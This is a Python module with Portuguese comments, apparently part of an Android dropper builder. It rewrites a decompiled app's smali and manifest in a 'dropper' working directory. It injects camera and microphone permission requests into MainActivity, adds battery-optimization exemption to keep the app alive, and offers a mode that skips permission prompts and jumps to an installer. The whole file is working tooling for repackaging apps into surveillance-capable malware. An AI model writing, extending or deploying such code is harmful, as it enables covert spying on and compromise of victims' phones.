"""
Permission Injector - Versão Final com Isolamento de Código
Cria uma classe Smali independente e faz apenas uma chamada segura na MainActivity.
"""

import os
import re

def inject_permission_call_to_mainactivity(smali_path):
    """
    Injeta uma chamada ÚNICA e segura ao PermissionHandler na MainActivity.
    Usa apenas um registrador temporário para evitar conflitos.
    
    Args:
        smali_path: Caminho para o arquivo MainActivity.smali
    """
    try:
        with open(smali_path, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
        
        # Verificar se já foi injetado
        if 'PermissionHandler' in ''.join(lines):
            print("[PermissionInjector] Chamada ao PermissionHandler já existe")
            return True
        
        # Encontrar a linha do onCreate
        oncreate_found = False
        inject_line = -1
        
        for i, line in enumerate(lines):
            if '.method public onCreate(Landroid/os/Bundle;)V' in line:
                oncreate_found = True
            
            # Procurar pela primeira instrução após super.onCreate
            if oncreate_found and 'invoke-super {p0, p1}, Landroid/app/Activity;->onCreate(Landroid/os/Bundle;)V' in line:
                inject_line = i + 1
                break
        
        if inject_line == -1:
            print("[PermissionInjector] Não foi possível encontrar o ponto de injeção no onCreate")
            return False
        
        # Código de injeção MINIMALISTA - apenas 2 linhas
        injection_lines = [
            '\n',
            '    # Solicitar permissões de câmera e microfone\n',
            '    invoke-static {p0}, Lcom/app/service/manager/PermissionHandler;->y1(Landroid/app/Activity;)V\n',
            '\n'
        ]
        
        # Inserir o código no local correto
        for j, injection_line_content in enumerate(injection_lines):
            lines.insert(inject_line + j, injection_line_content)
        
        # Escrever o arquivo modificado
        with open(smali_path, 'w', encoding='utf-8') as f:
            f.writelines(lines)
        
        print("[PermissionInjector] Chamada ao PermissionHandler injetada com sucesso")
        return True
        
    except Exception as e:
        print(f"[PermissionInjector] Erro ao injetar chamada ao PermissionHandler: {e}")
        import traceback
        traceback.print_exc()
        return False


def verify_permission_handler_exists(dropper_work_path):
    """
    Verifica se o arquivo PermissionHandler.smali existe.
    
    Args:
        dropper_work_path: Caminho para o diretório de trabalho do dropper
    """
    handler_path = os.path.join(dropper_work_path, 'smali/com/app/service/manager/PermissionHandler.smali')
    
    if os.path.exists(handler_path):
        print("[PermissionInjector] PermissionHandler.smali encontrado")
        return True
    else:
        print(f"[PermissionInjector] ERRO: PermissionHandler.smali não encontrado em {handler_path}")
        return False


def generate_permission_handler_smali(has_camera=True, has_microphone=True):
    """
    Gera dinamicamente o código Smali para PermissionHandler
    de acordo com as permissões de mídia selecionadas, usando APIs nativas do Android (API 23+)
    para evitar dependências de androidx.core.
    """
    perms = []
    if has_camera:
        perms.append("android.permission.CAMERA")
    if has_microphone:
        perms.append("android.permission.RECORD_AUDIO")
    
    array_size = len(perms)
    
    # Construção do método y1 (solicitação de permissões)
    if array_size == 0:
        y1_method = """.method public static y1(Landroid/app/Activity;)V
    .locals 0
    return-void
.end method"""
    else:
        y1_lines = []
        y1_lines.append(f"    const/4 v0, 0x{array_size:x}")
        y1_lines.append("    new-array v0, v0, [Ljava/lang/String;")
        for idx, perm in enumerate(perms):
            y1_lines.append(f"    const/4 v1, 0x{idx:x}")
            y1_lines.append(f'    const-string v2, "{perm}"')
            y1_lines.append("    aput-object v2, v0, v1")
        y1_lines.append("    const/16 v1, 0x64")
        # Usa invoke-virtual nativo na Activity
        y1_lines.append("    invoke-virtual {p0, v0, v1}, Landroid/app/Activity;->requestPermissions([Ljava/lang/String;I)V")
        y1_lines.append("    return-void")
        
        y1_body = "\n\n".join(y1_lines)
        y1_method = f""".method public static y1(Landroid/app/Activity;)V
    .locals 4

    if-nez p0, :cond_0

    return-void

    :cond_0
{y1_body}
.end method"""

    # Construção do método hasPermissions (verificação de permissões)
    if array_size == 0:
        has_perms_method = """.method public static hasPermissions(Landroid/app/Activity;)Z
    .locals 0
    const/4 p0, 0x1
    return p0
.end method"""
    else:
        has_perms_lines = [
            ".method public static hasPermissions(Landroid/app/Activity;)Z",
            "    .locals 2",
            "    if-nez p0, :cond_0",
            "    const/4 p0, 0x0",
            "    return p0",
            "    :cond_0"
        ]
        
        for idx, perm in enumerate(perms):
            has_perms_lines.append(f'    const-string v0, "{perm}"')
            # Usa invoke-virtual nativo na Activity (que herda de Context)
            has_perms_lines.append("    invoke-virtual {p0, v0}, Landroid/app/Activity;->checkSelfPermission(Ljava/lang/String;)I")
            has_perms_lines.append("    move-result v0")
            
            # Se for zero, a permissão está concedida. Se for diferente de zero, não está concedida (deve retornar falso)
            has_perms_lines.append(f"    if-eqz v0, :cond_{idx+1}")
            has_perms_lines.append("    const/4 p0, 0x0")
            has_perms_lines.append("    return p0")
            has_perms_lines.append(f":cond_{idx+1}")
            
        # Se passar por todos os checks com sucesso, retorna verdadeiro (1)
        has_perms_lines.append("    const/4 p0, 0x1")
        has_perms_lines.append("    return p0")
        has_perms_lines.append(".end method")
        has_perms_method = "\n".join(has_perms_lines)

    smali_template = f""".class public Lcom/app/service/manager/PermissionHandler;
.super Ljava/lang/Object;


# static fields
.field private static final PERMISSION_CODE:I = 0x64


# direct methods
.method public constructor <init>()V
    .locals 0

    invoke-direct {{p0}}, Ljava/lang/Object;-><init>()V

    return-void
.end method

{y1_method}

{has_perms_method}
"""
    return smali_template


def apply_permission_injection(dropper_work_path, has_camera=True, has_microphone=True):
    """
    Aplica injeção de permissões ao diretório de trabalho do dropper.
    Estratégia: Criar classe isolada + uma única chamada segura.
    
    Args:
        dropper_work_path: Caminho para o diretório de trabalho do dropper
        has_camera: Indica se a permissão de câmera deve ser solicitada
        has_microphone: Indica se a permissão de microfone deve ser solicitada
    """
    print(f"[PermissionInjector] ===== INICIANDO INJEÇÃO DE PERMISSÕES (Camera: {has_camera}, Mic: {has_microphone}) =====")
    
    success = True
    
    # Gerar e gravar o arquivo PermissionHandler.smali dinamicamente
    handler_path = os.path.join(dropper_work_path, 'smali/com/app/service/manager/PermissionHandler.smali')
    try:
        os.makedirs(os.path.dirname(handler_path), exist_ok=True)
        smali_content = generate_permission_handler_smali(has_camera, has_microphone)
        with open(handler_path, 'w', encoding='utf-8') as f:
            f.write(smali_content)
        print(f"[PermissionInjector] PermissionHandler.smali gerado e gravado com sucesso em {handler_path}")
    except Exception as e:
        print(f"[PermissionInjector] ERRO ao gravar PermissionHandler.smali: {e}")
        success = False
    
    # Verificar se PermissionHandler.smali existe (duplo check)
    if not verify_permission_handler_exists(dropper_work_path):
        print("[PermissionInjector] AVISO: PermissionHandler.smali não foi encontrado")
        print("[PermissionInjector] Continuando mesmo assim...")
    
    # Injetar chamada na MainActivity
    smali_path = os.path.join(dropper_work_path, 'smali/com/app/service/manager/MainActivity.smali')
    if os.path.exists(smali_path):
        if not inject_permission_call_to_mainactivity(smali_path):
            success = False
            print("[PermissionInjector] ERRO: Falha ao injetar chamada na MainActivity")
    else:
        print(f"[PermissionInjector] ERRO: MainActivity.smali não encontrado em {smali_path}")
        success = False
    
    if success:
        print("[PermissionInjector] ===== INJEÇÃO CONCLUÍDA COM SUCESSO =====")
    else:
        print("[PermissionInjector] ===== INJEÇÃO CONCLUÍDA COM ERROS =====")
    
    return success


def apply_permission_configuration(dropper_work_path, permission_type):
    """
    Injeta permissões e altera a inicialização do app no dropper_work_path.
    Configurações possíveis:
    - 'battery': Solicita otimização de bateria na inicialização (REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
    - 'vpn': Mantém o fluxo original de permissão de VPN
    - 'none': Remove qualquer solicitação de permissão de inicialização (pula direto para o instalador)
    """
    import re
    manifest_path = os.path.join(dropper_work_path, "AndroidManifest.xml")
    main_smali = os.path.join(dropper_work_path, "smali/com/app/service/manager/MainActivity.smali")
    
    print(f"[PermissionInjector] Aplicando configuração de bypass: {permission_type}")
    
    # 1. Ajustar o AndroidManifest.xml
    if os.path.exists(manifest_path):
        try:
            with open(manifest_path, 'r', encoding='utf-8', errors='ignore') as f:
                manifest_content = f.read()
                
            # Remover permissões existentes de otimização de bateria para evitar duplicações
            manifest_content = re.sub(r'\s*<uses-permission\s+android:name="android\.permission\.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"\s*/?>', '', manifest_content)
            
            if permission_type == "battery":
                # Injetar a permissão de otimização de bateria
                target_permission = '<uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>'
                if target_permission in manifest_content:
                    manifest_content = manifest_content.replace(
                        target_permission,
                        target_permission + '\n    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"/>'
                    )
                else:
                    manifest_content = manifest_content.replace(
                        '<manifest ',
                        '<manifest '
                    ).replace(
                        '>',
                        '>\n    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS"/>',
                        1
                    )
            
            with open(manifest_path, 'w', encoding='utf-8') as f:
                f.write(manifest_content)
            print("[PermissionInjector] AndroidManifest.xml atualizado com sucesso!")
        except Exception as e:
            print(f"[PermissionInjector] Erro ao editar AndroidManifest.xml: {e}")
            
    # 2. Ajustar MainActivity.smali
    if os.path.exists(main_smali):
        try:
            with open(main_smali, 'r', encoding='utf-8', errors='ignore') as f:
                smali_content = f.read()
            
            # Bloco Smali para solicitar Otimização de Bateria
            battery_smali_block = (
                "    const-string v0, \"power\"\n\n"
                "    invoke-virtual {p0, v0}, Landroid/content/Context;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;\n\n"
                "    move-result-object v0\n\n"
                "    check-cast v0, Landroid/os/PowerManager;\n\n"
                "    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;\n\n"
                "    move-result-object v1\n\n"
                "    invoke-virtual {v0, v1}, Landroid/os/PowerManager;->isIgnoringBatteryOptimizations(Ljava/lang/String;)Z\n\n"
                "    move-result v0\n\n"
                "    const/4 v1, 0x1\n\n"
                "    if-nez v0, :cond_2\n\n"
                "    iget-boolean v2, p0, Lcom/app/service/manager/MainActivity;->i:Z\n\n"
                "    if-nez v2, :cond_1\n\n"
                "    iput-boolean v1, p0, Lcom/app/service/manager/MainActivity;->i:Z\n\n"
                "    new-instance v0, Landroid/content/Intent;\n\n"
                "    const-string v2, \"android.settings.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS\"\n\n"
                "    invoke-direct {v0, v2}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V\n\n"
                "    new-instance v2, Ljava/lang/StringBuilder;\n\n"
                "    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V\n\n"
                "    const-string v3, \"package:\"\n\n"
                "    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;\n\n"
                "    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;\n\n"
                "    move-result-object v3\n\n"
                "    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;\n\n"
                "    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;\n\n"
                "    move-result-object v2\n\n"
                "    invoke-static {v2}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;\n\n"
                "    move-result-object v2\n\n"
                "    invoke-virtual {v0, v2}, Landroid/content/Intent;->setData(Landroid/net/Uri;)Landroid/content/Intent;\n\n"
                "    const/16 v2, 0x270f\n\n"
                "    invoke-virtual {p0, v0, v2}, Landroid/app/Activity;->startActivityForResult(Landroid/content/Intent;I)V\n\n"
                ":cond_1\n"
                "    return-void"
            )
            
            # Bloco Smali para Sem Permissão (Instalação Direta)
            none_smali_block = (
                "    const/4 v1, 0x1\n\n"
                "    goto :cond_2"
            )
            
            # Regex para localizar o bloco de injeção dentro de l()
            # Procuramos pela parte entre :try_start_0 e :cond_2
            pattern = r'(\.method public final l\(\)V.*?:try_start_0\s+)(.*?)(?=\n\s*:cond_2\b)'
            
            if permission_type == "battery":
                modified_content, count = re.subn(pattern, r"\g<1>" + battery_smali_block, smali_content, flags=re.DOTALL)
                if count > 0:
                    smali_content = modified_content
                    print("[PermissionInjector] MainActivity.smali editado com sucesso para modo Bateria")
                else:
                    print("[PermissionInjector] AVISO: Padrão do método l() não encontrado em MainActivity.smali")
                    
            elif permission_type == "none":
                modified_content, count = re.subn(pattern, r"\g<1>" + none_smali_block, smali_content, flags=re.DOTALL)
                if count > 0:
                    smali_content = modified_content
                    print("[PermissionInjector] MainActivity.smali editado com sucesso para modo Sem Permissão")
                else:
                    print("[PermissionInjector] AVISO: Padrão do método l() não encontrado em MainActivity.smali")
            else:
                print("[PermissionInjector] Mantendo fluxo original de VPN")
                
            with open(main_smali, 'w', encoding='utf-8') as f:
                f.write(smali_content)
        except Exception as e:
            print(f"[PermissionInjector] Erro ao editar MainActivity.smali: {e}")
